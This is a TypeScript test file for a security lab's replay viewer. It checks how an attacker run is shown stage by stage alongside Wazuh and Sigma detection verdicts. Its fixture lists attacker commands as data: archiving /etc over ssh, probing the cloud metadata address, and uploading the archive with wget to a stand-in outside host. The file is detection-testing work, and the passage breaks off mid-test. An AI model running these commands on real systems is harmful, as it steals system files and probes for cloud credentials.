// A run that nobody scripted, as a viewer gets it: an attacker's own actions, read from what the gateway carried, what
// crossed the box's port and what the range saw. What the head, the rail of stages, the action open in it, the map, the
// judged-by side and Analyse say of such a run, and the Runs list's words for it. The recordings are small ones written
// here by hand, read by the page's own reader.

import { fireEvent, render, within } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";
import { LiveView } from "../src/live/LiveView";
import type { LiveViewProps } from "../src/live/LiveView";
import { fitScale, stopAsk } from "../src/live/NetworkMap";
import { stopPlaces, wordsOnMap } from "../src/live/networkLayout";
import type { Box } from "../src/live/networkLayout";
import { readRecording } from "../src/live/recording";
import type { Alert, Defense, Network, Outcome, Recording, RecordingEvent, Step, StepVerdict } from "../src/live/recording";
import { recordedOutcomeWords, recordedScoreWords } from "../src/lib/recorded-runs";
import { at } from "./live-fixture";

afterEach(() => {
  vi.restoreAllMocks();
});

const NETWORK: Network = {
  hosts: [
    { id: "attacker", name: "attacker", role: "attacker's machine on the internet", kind: "attacker" },
    { id: "web", name: "web", role: "web application", kind: "host", addresses: ["10.0.0.5"] },
    { id: "build", name: "build", role: "build server", kind: "host", addresses: ["10.0.1.3"] },
    { id: "manager", name: "manager", role: "Wazuh manager", kind: "defense" },
  ],
  links: [
    { from: "attacker", to: "web", label: "edge" },
    { from: "web", to: "build", label: "inside" },
    { from: "web", to: "manager", label: "mgmt" },
    { from: "build", to: "manager", label: "mgmt" },
  ],
  sensors: [
    { id: "agent-web", name: "Wazuh agent", host: "web", records: "log lines" },
    { id: "agent-build", name: "Wazuh agent", host: "build", records: "log lines" },
  ],
  detectors: [
    { id: "wazuh", name: "Wazuh stock rules", rules: 10, when: "live" },
    { id: "sigma", name: "Published Sigma rules", rules: 20, when: "after the run" },
  ],
};

/** One action: what the model said, ran and got back, what crossed the box's port, and how the range's records tie to it. */
interface Act {
  id: string;
  stage: string;
  host: string;
  from?: string;
  start: number;
  said: string;
  ran: string;
  got?: string;
  tied?: Step["tied_by"];
  edge?: Step["edge"];
  /** The two defenses' verdicts: Wazuh's, Sigma's. */
  verdicts: [Outcome, Outcome];
}

const ACTS: Act[] = [
  { id: "a01", stage: "g1", host: "web", from: "attacker", start: 10, said: "I will look at the shop.", ran: "curl -s http://web/", got: "exit code 0\r\n<html>", tied: "address", edge: [{ host: "web", address: "10.0.0.5", port: 80, protocol: "tcp", conversations: 1, passed: true, answered: true }], verdicts: ["seen", "alerted"] },
  { id: "a02", stage: "g2", host: "web", from: "attacker", start: 20, said: "I will list the system.", ran: "uname -a", got: "exit code 0\nLinux web", tied: "session", verdicts: ["seen", "seen"] },
  { id: "a03", stage: "g3", host: "build", from: "web", start: 30, said: "With the key it found, I will copy build's /etc.", ran: `ssh deploy@build "tar -zcf - /etc" ${"x".repeat(1_965)}`, tied: "session", verdicts: ["seen", "seen"] },
  { id: "a04", stage: "g4", host: "attacker", start: 40, said: "I will try the cloud metadata address.", ran: "curl -s http://169.254.169.254/", got: "exit code 7", tied: "moment", edge: [{ address: "169.254.169.254", port: 80, protocol: "tcp", conversations: 1, passed: false, answered: false }], verdicts: ["inconclusive", "inconclusive"] },
  { id: "a05", stage: "g5", host: "web", from: "attacker", start: 50, said: "I will upload the archive.", ran: "wget --post-file=etc.tar.gz https://inet/", got: "exit code 0", tied: "session", verdicts: ["seen", "seen"] },
];

const STAGES = [
  { id: "g1", title: "At web, from outside", plain: "1 action against web from the attacker's own address." },
  { id: "g2", title: "On web", plain: "1 action in a login on web that came from attacker." },
  { id: "g3", title: "On build", plain: "1 action in a login on build that came from web." },
  { id: "g4", title: "In the box", plain: "1 action that reached no target." },
  { id: "g5", title: "On web", plain: "1 action in a login on web that came from attacker." },
];

/** One defense's verdict on an action, `index` 0 for Wazuh's and 1 for Sigma's. */
function verdictOf(act: Act, index: 0 | 1): StepVerdict {
  const reached = act.tied === "address" || act.tied === "session";
  const outcome = act.verdicts[index];
  return {
    visibility: outcome === "alerted" ? { answer: "alert", basis: "a rule matched", events: 1 } : reached ? { answer: "telemetry only", basis: "the sensors recorded it", events: 1 } : { answer: "inconclusive", basis: "nothing in the range names the box" },
    outcome,
    ...(reached ? { first_event: at(act.start + 0.5) } : {}),
    ...(outcome === "alerted" ? { first_alert: at(act.start + 0.5) } : {}),
  };
}

function stepOf(act: Act): Step {
  return {
    id: act.id,
    order: Number(act.id.slice(1)),
    role: "test",
    title: act.said,
    host: act.host,
    ...(act.from ? { from: act.from } : {}),
    started: at(act.start),
    ended: at(act.start + 2),
    stage: act.stage,
    happened: { answer: "inconclusive", basis: "What came back began with exit code 0; nothing checked whether it took effect." },
    ...verdictOf(act, 0),
    agent: { said: act.said, tool: "run", ran: act.ran, ...(act.got ? { got: act.got } : {}), request: Number(act.id.slice(1)) + 2 },
    edge: act.edge ?? [],
    ...(act.tied ? { tied_by: act.tied } : {}),
  };
}

function eventOf(act: Act): RecordingEvent {
  return { id: `${act.id}-e`, time: at(act.start + 0.5), host: act.host, sensor: `agent-${act.host}`, kind: "log line", text: `line of ${act.id}`, step: act.id, tied_by: act.tied === "address" ? "address" : "account" };
}

/**
 * Five actions of a scripted stand-in in five stages, judged by stock Wazuh live and by published Sigma rules after the
 * run: four reached the range, one stayed in the box. Sigma alerted on the first. The goal was reached at the end of
 * the fifth.
 */
function standIn(change: (value: Record<string, unknown>) => void = () => {}, acts: readonly Act[] = ACTS, stages: readonly { id: string; title: string; plain: string }[] = STAGES): Recording {
  const reachedActs = acts.filter((act) => act.tied === "address" || act.tied === "session");
  const events = reachedActs.map(eventOf);
  // Sigma's one rule alerted on each action that Sigma's verdict says it alerted on.
  const alerts: Alert[] = acts.filter((act) => act.verdicts[1] === "alerted").map((act, index) => ({ id: `s${index + 1}`, time: at(act.start + 0.5), host: act.host, detector: "sigma", rule: { id: "sqli", title: "SQL Injection Strings In URI", level: "high", origin: "pinned" }, counts: true, step: act.id, events: [`${act.id}-e`] }));
  const scoreOf = (index: 0 | 1, extra: Record<string, number>) => ({
    counts: "actions" as const,
    steps: acts.length,
    reached: reachedActs.length,
    took_effect: 0,
    alerted: reachedActs.filter((act) => act.verdicts[index] === "alerted").length,
    seen: reachedActs.filter((act) => act.verdicts[index] === "seen").length,
    unseen: 0,
    stopped: 0,
    goal_reached: true,
    goal_seconds: 42,
    ...extra,
  });
  const defenseOf = (index: 0 | 1): Defense => ({
    id: index === 0 ? "wazuh-stock" : "sigma-public",
    name: index === 0 ? "Wazuh with its stock rules" : "Public Sigma rules on host logs",
    sensors: ["agent-web", "agent-build"],
    detectors: [index === 0 ? "wazuh" : "sigma"],
    steps: Object.fromEntries(acts.map((act) => [act.id, verdictOf(act, index)])),
    score: scoreOf(index, index === 1 ? { first_alert_seconds: 0.5 } : {}),
    judged: index === 0 ? "live" : "after",
  });
  const value: Record<string, unknown> = {
    schema: "bluefire.recording/1",
    id: "standin-fixture",
    title: "5 actions of a scripted stand-in against a network of 4 hosts",
    kind: "attack path",
    source: { engine: "bluefire-lab range", environment: "tests", started: at(0), finished: at(60), tools: [] },
    network: NETWORK,
    attacker: {
      kind: "stand-in",
      name: "A scripted stand-in",
      description: "A scripted stand-in, a program of this project with no AI in it, ran inside a closed box.",
      told: "You stand on a machine on the internet, and the goal is this: build's signing secret reaches inet.",
      model: "stand-in-model",
      goal: "build's signing secret reaches inet",
    },
    box: { closed: true, tries: [{ way: "A public address", target: "1.1.1.1:443", from_box: "closed", from_container: "closed", passed: true }], dropped: 88 },
    gateway: { requests: 47, refused: 5, replies: 40, spent_usd: 0.4, cap_usd: 0.5, seconds: 1500, closed: "spend_cap" },
    stages,
    guards: [],
    steps: acts.map(stepOf),
    events,
    alerts,
    score: scoreOf(0, {}),
    defenses: [defenseOf(0), defenseOf(1)],
    notes: [],
  };
  change(value);
  return readRecording(JSON.parse(JSON.stringify(value)));
}

/**
 * A long run made of the five actions over and over, `total` actions half a minute apart, so a run of hundreds lasts
 * hours. Its stages are as the lab sets them for a run of more stretches than it has stages: each stage is every action
 * at one place, so the attacker comes back to a stage it has left. Of the copies of the first action Sigma alerted on
 * every other one. The goal was reached at the end of the last action.
 */
function longRun(total: number): Recording {
  const places = [
    { id: "p1", title: "At web, from outside", plain: "Every action against web from the attacker's own address." },
    { id: "p2", title: "On web", plain: "Every action in a login on web that came from attacker." },
    { id: "p3", title: "On build", plain: "Every action in a login on build that came from web." },
    { id: "p4", title: "In the box", plain: "Every action that reached no target." },
  ];
  const placeOf = ["p1", "p2", "p3", "p4", "p2"];
  const acts = Array.from({ length: total }, (_, place): Act => {
    const model = ACTS[place % ACTS.length] as Act;
    const verdicts: [Outcome, Outcome] = place % 10 === 5 ? ["seen", "seen"] : model.verdicts;
    return { ...model, id: `a${String(place + 1).padStart(4, "0")}`, stage: placeOf[place % ACTS.length] as string, start: 10 + place * 30, verdicts };
  });
  const end = 10 + (total - 1) * 30 + 2;
  return standIn(
    (raw) => {
      raw.id = "long-fixture";
      raw.title = `${total} actions made of five for a test`;
      (raw.source as { finished: string }).finished = at(end + 8);
      for (const score of [raw.score, ...(raw.defenses as { score: unknown }[]).map((defense) => defense.score)] as { goal_seconds: number }[]) score.goal_seconds = end;
    },
    acts,
    places,
  );
}

function open(value: Recording, initial: LiveViewProps["initial"]) {
  vi.spyOn(HTMLElement.prototype, "clientWidth", "get").mockReturnValue(1500);
  vi.spyOn(HTMLElement.prototype, "clientHeight", "get").mockReturnValue(520);
  return render(<LiveView recording={value} initial={initial} />);
}

const text = (container: Element, selector: string) => container.querySelector(selector)?.textContent ?? null;
const texts = (container: Element, selector: string) => [...container.querySelectorAll(selector)].map((item) => item.textContent ?? "");

describe("the head of a run nobody scripted", () => {
  it("leads with the outcome in the attacker's own name, then that no guard was on, then the chosen defense's count over the actions that reached the range so far", () => {
    const { container, unmount } = open(standIn(), { step: "a03", at: 1.5, paused: true, defense: "sigma-public" });
    expect(text(container, ".lv-winning")).toBe("A scripted stand-in has not reached its goal.");
    expect(text(container, ".lv-path-where")).toBe("No guard was on in this run.");
    expect(text(container, ".lv-path-detail")).toBe("Public Sigma rules on host logs has alerted on 1 of 3 actions that reached the range so far.");
    unmount();
  });

  it("says at the end when the goal was reached, and counts the action that reached nothing apart", () => {
    const { container, unmount } = open(standIn(), { step: "a05", at: 2, paused: true, defense: "sigma-public" });
    expect(text(container, ".lv-winning")).toBe("A scripted stand-in reached its goal, 00:42.0 into the run.");
    expect(text(container, ".lv-path-detail")).toBe("Public Sigma rules on host logs alerted on 1 of 4 actions that reached the range. 1 action reached nothing and is not counted.");
    // Nothing checked whether an action took effect: no count of that is shown anywhere.
    expect(container.textContent).not.toMatch(/took effect/);
    unmount();
  });

  it("says the box and the gateway once, in one line, with what the attacker was told one click away", () => {
    const { container, unmount } = open(standIn(), { step: "a01", at: 1.5, paused: true });
    expect(text(container, ".lv-said-line")).toBe("The box was closed; the gateway carried 47 requests, refused 5, spent $0.40 of $0.50; its spending cap closed it.");
    expect(container.querySelectorAll(".lv-said-line")).toHaveLength(1);
    // Its tooltip: the box's own tries, and what the rules at its port dropped of the box's frames.
    expect(container.querySelector(".lv-said-line")?.getAttribute("title")).toBe(
      "Before anything started in it, the box tried 1 way out:\nA public address (1.1.1.1:443): from the box closed, from a container it started closed\nThe rules at the box's port dropped 88 frames from the box during the run.",
    );
    fireEvent.click(within(container).getByRole("button", { name: "What it was told" }));
    const told = within(container).getByRole("dialog", { name: "What the attacker was told at the start" });
    expect(text(told, "blockquote")).toBe("You stand on a machine on the internet, and the goal is this: build's signing secret reaches inet.");
    // A stand-in asked a stub of this project in a model's place: the stub is never called a model.
    expect(text(told, ".lv-told-model")).toBe("The stub it asked, as the gateway named it: stand-in-model");
    expect(told.textContent).not.toMatch(/model, as/);
    unmount();
  });

  it("names an attack tool's model as its model, where a stand-in's stub is named as a stub", () => {
    const agent = standIn((raw) => {
      raw.attacker = { kind: "agent", description: "An attack tool with a model ran inside a closed box.", told: "Reach build's signing secret.", model: "some-model-1", goal: "build's signing secret reaches inet" };
    });
    const watching = open(agent, { step: "a01", at: 1.5, paused: true });
    fireEvent.click(within(watching.container).getByRole("button", { name: "What it was told" }));
    expect(text(within(watching.container).getByRole("dialog", { name: "What the attacker was told at the start" }), ".lv-told-model")).toBe("Its model, as the gateway named it: some-model-1");
    watching.unmount();
    for (const [value, word] of [
      [agent, "model"],
      [standIn(), "stub"],
    ] as const) {
      const { container, unmount } = open(value, { mode: "analyse" });
      expect(text(within(container).getByRole("region", { name: "The run in stages" }), ".lv-ar-pick")).toBe(`Choose an action to see what the ${word} said, what it ran, what came back and what each defense made of it.`);
      unmount();
    }
  });

  it("says when the gateway's time limit closed the run", () => {
    const value = standIn((raw) => {
      raw.gateway = { requests: 495, refused: 5, spent_usd: 4.88, cap_usd: 5, seconds: 9000, closed: "time_limit" };
    });
    const { container, unmount } = open(value, { step: "a01", at: 1.5, paused: true });
    expect(text(container, ".lv-said-line")).toBe("The box was closed; the gateway carried 495 requests, refused 5, spent $4.88 of $5.00; its time limit closed it.");
    unmount();
  });
});

describe("the rail of the run's stages", () => {
  it("holds every stage with how many actions it has, the current one open with its actions as marks", () => {
    const { container, unmount } = open(standIn(), { step: "a03", at: 1.5, paused: true });
    const rail = within(container).getByRole("complementary", { name: "The run in stages" });
    expect(text(rail, ".lv-ar-head b")).toBe("The run in 5 stages");
    expect(text(rail, ".lv-ar-head span")).toBe("5 actions: 4 reached the range, 1 reached nothing");
    expect(texts(rail, ".lv-ar-row b")).toEqual(["At web, from outside", "On web", "On build", "In the box", "On web"]);
    expect(texts(rail, ".lv-ar-count")).toEqual(["1 action", "1 action", "1 action", "1 action", "1 action"]);
    expect(rail.querySelector(".lv-ar-stage.is-open .lv-ar-row b")?.textContent).toBe("On build");
    expect(within(rail).getByRole("group", { name: "On build: every action" }).querySelectorAll(".lv-smark")).toHaveLength(1);
    expect(text(rail, ".lv-ar-counter .lv-race-key")).toBe("A scripted stand-in");
    expect(text(rail, ".lv-ar-counter .lv-race-value")).toBe("3of 5 actions");
    unmount();
  });

  it("folds the stages far from the current one into a row before it and one after it when the rail is too short for them", () => {
    vi.spyOn(HTMLElement.prototype, "scrollHeight", "get").mockReturnValue(5_000);
    const { container, unmount } = open(standIn(), { step: "a03", at: 1.5, paused: true });
    const rail = within(container).getByRole("complementary", { name: "The run in stages" });
    expect(texts(rail, ".lv-ar-row b")).toEqual(["Stages 1 to 2", "On build", "Stages to come 4 to 5"]);
    expect(texts(rail, ".lv-ar-count")).toEqual(["2 actions", "1 action", "2 actions"]);
    unmount();
  });

  it("marks a stage's actions one by one while a row holds them: the open stage's 60 as marks to go to, a closed stage's 30 as thin marks", () => {
    const { container, unmount } = open(longRun(150), { step: "a0077", at: 0.2, paused: true });
    const rail = within(container).getByRole("complementary", { name: "The run in stages" });
    expect(texts(rail, ".lv-ar-row b")).toEqual(["At web, from outside", "On web", "On build", "In the box"]);
    expect(texts(rail, ".lv-ar-count")).toEqual(["30 actions", "60 actions", "30 actions", "30 actions"]);
    expect(within(rail).getByRole("group", { name: "On web: every action" }).querySelectorAll("button")).toHaveLength(60);
    const closed = [...rail.querySelectorAll(".lv-ar-stage:not(.is-open)")].map((stage) => stage.querySelectorAll(".lv-ar-ticks i").length);
    expect(closed).toEqual([30, 30, 30]);
    unmount();
  });

  it("shows a stage of more actions than a row of marks holds as a bar of how many got each verdict, and the open stage's too once its marks would take more than a few rows", () => {
    // Action 152 of 300, on screen and not yet judged: the attacker is back on web, a stage of 120 actions.
    const { container, unmount } = open(longRun(300), { step: "a0152", at: 0.2, paused: true });
    const rail = within(container).getByRole("complementary", { name: "The run in stages" });
    expect(texts(rail, ".lv-ar-count")).toEqual(["60 actions", "120 actions", "60 actions", "60 actions"]);
    // The open stage: one bar named with its counts, and no mark for each of its 120 actions.
    expect(within(rail).getByRole("img", { name: "On web: 120 actions, 60 seen with no alert, 1 running, 59 still to come" })).toBeTruthy();
    expect(within(rail).queryByRole("group", { name: "On web: every action" })).toBeNull();
    expect(text(rail, ".lv-ar-open-head b")).toBe("Action 152");
    // The closed stages: a block for each verdict that some of the stage's actions got, with what is still to come last.
    const closed = [...rail.querySelectorAll(".lv-ar-stage:not(.is-open)")].map((stage) => [...stage.querySelectorAll(".lv-ar-ticks i")].map((block) => block.getAttribute("title")));
    expect(closed).toEqual([
      ["31 of 60 actions seen, no alert", "29 of 60 actions still to come"],
      ["30 of 60 actions seen, no alert", "30 of 60 actions still to come"],
      ["30 of 60 actions inconclusive", "30 of 60 actions still to come"],
    ]);
    unmount();
  });

  it("calls folded stages still to come only when none of their actions has begun: stages the attacker has been to and may come back to are named by their numbers alone", () => {
    vi.spyOn(HTMLElement.prototype, "scrollHeight", "get").mockReturnValue(5_000);
    const { container, unmount } = open(longRun(300), { step: "a0152", at: 0.2, paused: true });
    const rail = within(container).getByRole("complementary", { name: "The run in stages" });
    expect(texts(rail, ".lv-ar-row b")).toEqual(["At web, from outside", "On web", "Stages 3 to 4"]);
    expect(texts(rail, ".lv-ar-count")).toEqual(["60 actions", "120 actions", "120 actions"]);
    unmount();
  });

  it("counts a run of a thousand actions with its thousands marked, in the counter, over the stages and on the transport", () => {
    const { container, unmount } = open(longRun(1_000), { step: "a1000", at: 0.2, paused: true });
    const rail = within(container).getByRole("complementary", { name: "The run in stages" });
    expect(text(rail, ".lv-ar-counter .lv-race-value")).toBe("1,000of 1,000 actions");
    expect(text(rail, ".lv-ar-head span")).toBe("1,000 actions: 800 reached the range, 200 reached nothing");
    expect(text(container, ".lv-stepno b")).toMatch(/ of 1,000$/);
    unmount();
  });
});

describe("the action open in the rail", () => {
  it("shows what the model said, what it ran and what came back, what crossed the box's port, and every defense's verdict under how it judged", () => {
    const { container, unmount } = open(standIn(), { step: "a01", at: 1.5, paused: true });
    const rail = within(container).getByRole("complementary", { name: "The run in stages" });
    expect(text(rail, ".lv-ar-open-head b")).toBe("Action 1");
    expect(text(rail, ".lv-ar-open-head span")).toBe("00:00.0 into the run · from attacker to web · gateway record 3");
    expect(text(rail, ".lv-ar-said")).toBe("I will look at the shop.");
    expect(texts(rail, ".lv-ar-code")).toEqual(["curl -s http://web/", "exit code 0\n<html>"]);
    expect(text(rail, ".lv-ar-edge li")).toBe("web 10.0.0.5:80/tcp 1 conversation, answered");
    const verdicts = within(rail).getByRole("group", { name: "What each defense made of it" });
    expect(texts(verdicts, ".lv-ar-judged")).toEqual(["Judged live", "Judged after the run"]);
    expect(within(verdicts).getByRole("button", { name: "Wazuh with its stock rules, judged live: seen, no alert" })).toBeTruthy();
    expect(within(verdicts).getByRole("button", { name: "Public Sigma rules on host logs, judged after the run: alerted" })).toBeTruthy();
    expect(text(verdicts, ".lv-ar-verdicts-head span")).toBe("tied by the box's own address");
    unmount();
  });

  it("opens what it ran whole over the map, under the outcome, with its length, where the recording may have cut it", () => {
    const { container, unmount } = open(standIn(), { step: "a03", at: 1.5, paused: true });
    const rail = within(container).getByRole("complementary", { name: "The run in stages" });
    const opener = within(rail).getByRole("button", { name: "Open whole · 2,000 characters" });
    fireEvent.click(opener);
    const whole = within(container).getByRole("dialog", { name: "Action 3: what it ran" });
    expect(whole.textContent).toContain('ssh deploy@build "tar -zcf - /etc"');
    expect(whole.textContent).toContain("2,000 characters, the most the recording keeps of it: the rest may have been cut");
    // It stands in the box of the map and the log, which is under the outcome and the race line, so it covers neither.
    expect(container.querySelector(".lv-main")?.contains(whole)).toBe(true);
    expect(within(container).getByRole("button", { name: "Close" })).toBe(document.activeElement);
    fireEvent.keyDown(whole, { key: "Escape" });
    expect(within(container).queryByRole("dialog")).toBeNull();
    // Shut, it gives the focus back to the button that opened it.
    expect(document.activeElement).toBe(opener);
    expect(text(rail, ".lv-ar-facts div:nth-child(2) dd")).toBe("Nothing came back.");
    unmount();
  });

  it("says an action that reached nothing acted in the box, and that nothing in the range names the box", () => {
    const { container, unmount } = open(standIn(), { step: "a04", at: 1.5, paused: true });
    const rail = within(container).getByRole("complementary", { name: "The run in stages" });
    expect(text(rail, ".lv-ar-open-head span")).toBe("00:30.0 into the run · in the box · gateway record 6");
    expect(text(rail, ".lv-ar-edge li")).toBe("169.254.169.254:80/tcp 1 conversation, dropped at the box's port");
    expect(text(rail, ".lv-ar-verdicts-head span")).toBe("nothing in the range names the box");
    expect(texts(rail, ".lv-ar-v")).toEqual(["inconclusive", "inconclusive"]);
    unmount();
  });

  it("names a frame with no port by its protocol, or by its frame type to a hardware address", () => {
    const value = standIn((raw) => {
      const steps = raw.steps as Record<string, unknown>[];
      const inBox = steps.find((item) => item.id === "a04");
      if (!inBox) throw new Error("no action a04");
      inBox.edge = [
        { address: "10.0.0.1", protocol: "arp", conversations: 1, passed: false, answered: false },
        { address: "01:80:c2:00:00:0e", protocol: "0x88cc", conversations: 2, passed: false, answered: false },
      ];
    });
    const { container, unmount } = open(value, { step: "a04", at: 1.5, paused: true });
    expect(texts(container, ".lv-ar-edge li")).toEqual(["10.0.0.1 (arp) 1 conversation, dropped at the box's port", "01:80:c2:00:00:0e (frame type 0x88cc) 2 conversations, dropped at the box's port"]);
    unmount();
  });

  it("gives no time as measured when the recording says its times are unverified", () => {
    const value = standIn((raw) => {
      const source = raw.source as Record<string, unknown>;
      source.setup = { time_comparison: "unverified" };
      for (const item of [raw, ...(raw.defenses as Record<string, unknown>[])]) {
        const score = item.score as Record<string, unknown>;
        delete score.goal_seconds;
        delete score.first_alert_seconds;
      }
    });
    const { container, unmount } = open(value, { step: "a02", at: 1.5, paused: true });
    expect(text(container, ".lv-ar-open-head span")).toBe("Time unverified · from attacker to web · gateway record 4");
    expect(container.querySelector(".lv-unverified")?.textContent).toContain("Time unverified");
    unmount();
  });
});

describe("the map and the judged-by side of a run nobody scripted", () => {
  it("draws the action on screen alone, named by its stage, and an action that reached nothing at the attacker's machine", () => {
    const one = open(standIn(), { step: "a03", at: 1.5, paused: true });
    expect(texts(one.container, ".lv-door-title")).toEqual(["On build"]);
    expect(texts(one.container, ".lv-hop-number")).toEqual(["3"]);
    expect(one.container.querySelector(".lv-stay")).toBeNull();
    one.unmount();
    const box = open(standIn(), { step: "a04", at: 1.5, paused: true });
    expect(box.container.querySelector(".lv-stay")?.textContent).toBe("4In the box");
    expect(box.container.querySelector(".lv-loop.is-stay")).not.toBeNull();
    expect(box.container.querySelectorAll(".lv-door-title, .lv-hop-number")).toHaveLength(0);
    box.unmount();
  });

  it("keeps a place for the action in the box, and names a door's stage by its line only where the name stands clear of every host's words and alert chip", () => {
    const value = standIn();
    const ask = stopAsk(value);
    expect(ask.alone).toBe(true);
    expect(ask.stays).toEqual([{ host: "attacker", title: "In the box", numbers: "4" }]);
    const meet = (a: Box, b: Box) => Math.min(a[2], b[2]) - Math.max(a[0], b[0]) > 0 && Math.min(a[3], b[3]) - Math.max(a[1], b[1]) > 0;
    let named = 0;
    for (const [width, height] of [
      [1200, 520],
      [1500, 620],
      [1900, 700],
    ] as const) {
      const { layout } = fitScale(value, width, height, null, false);
      const places = stopPlaces(layout);
      expect(places?.stays.get("attacker")).toBeDefined();
      // Web wears the chip of Sigma's alert on the first action under its words: no stage's name stands on it, or on any other word.
      const words = wordsOnMap(layout);
      for (const door of ask.doors) {
        const place = places?.doors.get(door.key)?.title;
        if (!place || !door.title) continue;
        named += 1;
        // The name as the map draws it, 10.5 px spaced capitals, and the few pixels kept round it.
        const reach = (door.title.length * 8.4 + 4) / 2 + 4;
        const box: Box = [place.x - reach, place.y - 6.5 - 4, place.x + reach, place.y + 6.5 + 4];
        for (const other of words) expect(meet(box, other), `${door.title} at ${width} by ${height}`).toBe(false);
      }
    }
    expect(named).toBeGreaterThan(0);
  });

  it("leads the list of defenses with the chosen one on the action on screen, counted over the actions that reached the range", () => {
    const mid = open(standIn(), { step: "a03", at: 1.5, paused: true, defense: "sigma-public" });
    const verdict = mid.container.querySelector(".lv-ds-verdict");
    expect(text(verdict ?? mid.container, ".lv-ds-verdict-n")).toBe("Action 3");
    expect(text(verdict ?? mid.container, ".lv-ds-verdict-word")).toBe("seen, no alert");
    expect(text(verdict ?? mid.container, ".lv-ds-verdict-counts")).toBe("Alerted on 1 of 3 actions that reached the range so far (4 in the whole run).");
    mid.unmount();
    const box = open(standIn(), { step: "a04", at: 1.5, paused: true });
    expect(text(box.container, ".lv-ds-verdict-word")).toBe("inconclusive");
    expect(text(box.container, ".lv-ds-verdict small")).toBe("reached nothing, not counted");
    box.unmount();
  });
});

describe("Analyse of a run nobody scripted", () => {
  it("leads with the outcome, counts each defense over the actions that reached the range, and lists every stage with a row per action", () => {
    const { container, unmount } = open(standIn(), { mode: "analyse" });
    expect(text(container, ".lv-analyse .lv-winning")).toBe("A scripted stand-in reached its goal, 00:42.0 into the run.");
    const table = within(container).getByRole("group", { name: "The defenses side by side" });
    const counts = [...table.querySelectorAll(".lv-dtab-row")].map((row) => texts(row, ".lv-dtab-n").slice(0, 3));
    // Never 0, 0 and 0 because nothing took effect: the counts are over the four actions that reached the range.
    expect(counts).toEqual([
      ["0", "4", "0"],
      ["1", "3", "0"],
    ]);
    expect(text(container, ".lv-an-said")).toBe("Counted over the 4 actions that reached the range. 1 action reached nothing and is not counted.");
    const stages = within(container).getByRole("region", { name: "The run in stages" });
    expect(texts(stages, ".lv-ar-row b")).toEqual(["At web, from outside", "On web", "On build", "In the box", "On web"]);
    expect(stages.querySelectorAll(".lv-ar-action")).toHaveLength(5);
    expect(within(stages).getByRole("img", { name: "Wazuh with its stock rules: seen, no alert; Public Sigma rules on host logs: alerted" })).toBeTruthy();
    unmount();
  });

  it("says beside each defense in the table how it judged: live, or after the run", () => {
    const { container, unmount } = open(standIn(), { mode: "analyse" });
    const table = within(container).getByRole("group", { name: "The defenses side by side" });
    const rows = [...table.querySelectorAll(".lv-dtab-row")].map((row) => [text(row, ".lv-dtab-name"), text(row, ".lv-dtab-judged")]);
    expect(rows).toEqual([
      ["Wazuh with its stock rules", "Judged live"],
      ["Public Sigma rules on host logs", "Judged after the run"],
    ]);
    unmount();
  });

  it("sets each defense's verdicts in the table as one strip in the run's stages, a slice for every action named with its stage and verdict", () => {
    const { container, unmount } = open(standIn(), { mode: "analyse" });
    const table = within(container).getByRole("group", { name: "The defenses side by side" });
    const sigma = [...table.querySelectorAll(".lv-dtab-row")][1];
    if (!sigma) throw new Error("The table has no row for Sigma.");
    expect(sigma.querySelector(".lv-sstrip")?.getAttribute("aria-label")).toBe("Public Sigma rules on host logs, every action");
    const parts = [...sigma.querySelectorAll(".lv-sstage")].map((part) => [...part.querySelectorAll(".lv-smark")].map((slice) => slice.getAttribute("title")));
    expect(parts).toEqual([["Action 1, At web, from outside: alerted"], ["Action 2, On web: seen, no alert"], ["Action 3, On build: seen, no alert"], ["Action 4, In the box: inconclusive"], ["Action 5, On web: seen, no alert"]]);
    // The head over the strips says how they are set: stage by stage, which need not be the order the actions ran in.
    expect(text(table, ".lv-dtab-marks-head")).toBe("Actions by stage");
    unmount();
  });

  it("shows a run of more actions than a strip can mark one by one as each stage's share of every verdict, so the alerts among hundreds still show, and tells its times in hours", () => {
    const { container, unmount } = open(longRun(300), { mode: "analyse" });
    expect(text(container, ".lv-analyse .lv-winning")).toBe("A scripted stand-in reached its goal, 2:29:42.0 into the run.");
    const table = within(container).getByRole("group", { name: "The defenses side by side" });
    expect(text(table, ".lv-dtab-marks-head")).toBe("Actions by stage");
    const rows = [...table.querySelectorAll(".lv-dtab-row")];
    expect(rows.map((row) => texts(row, ".lv-dtab-n").slice(0, 3))).toEqual([
      ["0", "240", "0"],
      ["30", "210", "0"],
    ]);
    const sigma = rows[1];
    if (!sigma) throw new Error("The table has no row for Sigma.");
    expect(sigma.querySelector(".lv-sstrip")?.getAttribute("aria-label")).toBe("Public Sigma rules on host logs, how many actions of each stage got each verdict");
    const parts = [...sigma.querySelectorAll(".lv-sstage")].map((part) => within(part as HTMLElement).getAllByRole("img").map((block) => block.getAttribute("aria-label")));
    expect(parts).toEqual([
      ["At web, from outside: 30 of 60 actions alerted", "At web, from outside: 30 of 60 actions seen, no alert"],
      ["On web: 120 of 120 actions seen, no alert"],
      ["On build: 60 of 60 actions seen, no alert"],
      ["In the box: 60 of 60 actions inconclusive"],
    ]);
    // The first alert against a goal reached two and a half hours later, to the minute.
    expect(text(sigma, ".lv-dtab-first small")).toBe("2 h 30 min before the goal");
    unmount();
  });

  it("opens what the range recorded of the open action: the rules that matched, each sensor's count and its events, as the chosen defense judged it", () => {
    // Arrived from watch mode's "in Analyse", on the first action, which Sigma alerted on.
    const { container, unmount } = open(standIn(), { mode: "analyse", select: "a01", defense: "sigma-public" });
    const stages = within(container).getByRole("region", { name: "The run in stages" });
    fireEvent.click(within(stages).getByRole("button", { name: "What the range recorded · 1 event, 1 rule matched" }));
    const proof = within(stages).getByRole("dialog", { name: "Action 1: what the range recorded" });
    expect(proof.textContent).toContain("as Public Sigma rules on host logs judged it");
    expect(texts(proof, ".lv-dt-sec h4").map((head) => head.split(/(?<=matched|recorded|Events)/)[0])).toEqual(["Rules that matched", "What the sensors recorded", "Events"]);
    expect(text(proof, ".lv-dt-rule")).toBe("SQL Injection Strings In URI");
    expect(text(proof, ".lv-dt-text")).toBe("line of a01");
    fireEvent.keyDown(proof, { key: "Escape" });
    expect(within(stages).queryByRole("dialog")).toBeNull();
    unmount();
  });

  it("opens an action from its row, and watches the run from there", () => {
    const { container, unmount } = open(standIn(), { mode: "analyse" });
    const stages = within(container).getByRole("region", { name: "The run in stages" });
    expect(text(stages, ".lv-ar-pick")).toContain("Choose an action");
    fireEvent.click(within(stages).getByRole("button", { name: /I will try the cloud metadata address/ }));
    expect(text(stages, ".lv-ar-open-head b")).toBe("Action 4");
    fireEvent.click(within(stages).getByRole("button", { name: "Watch from here" }));
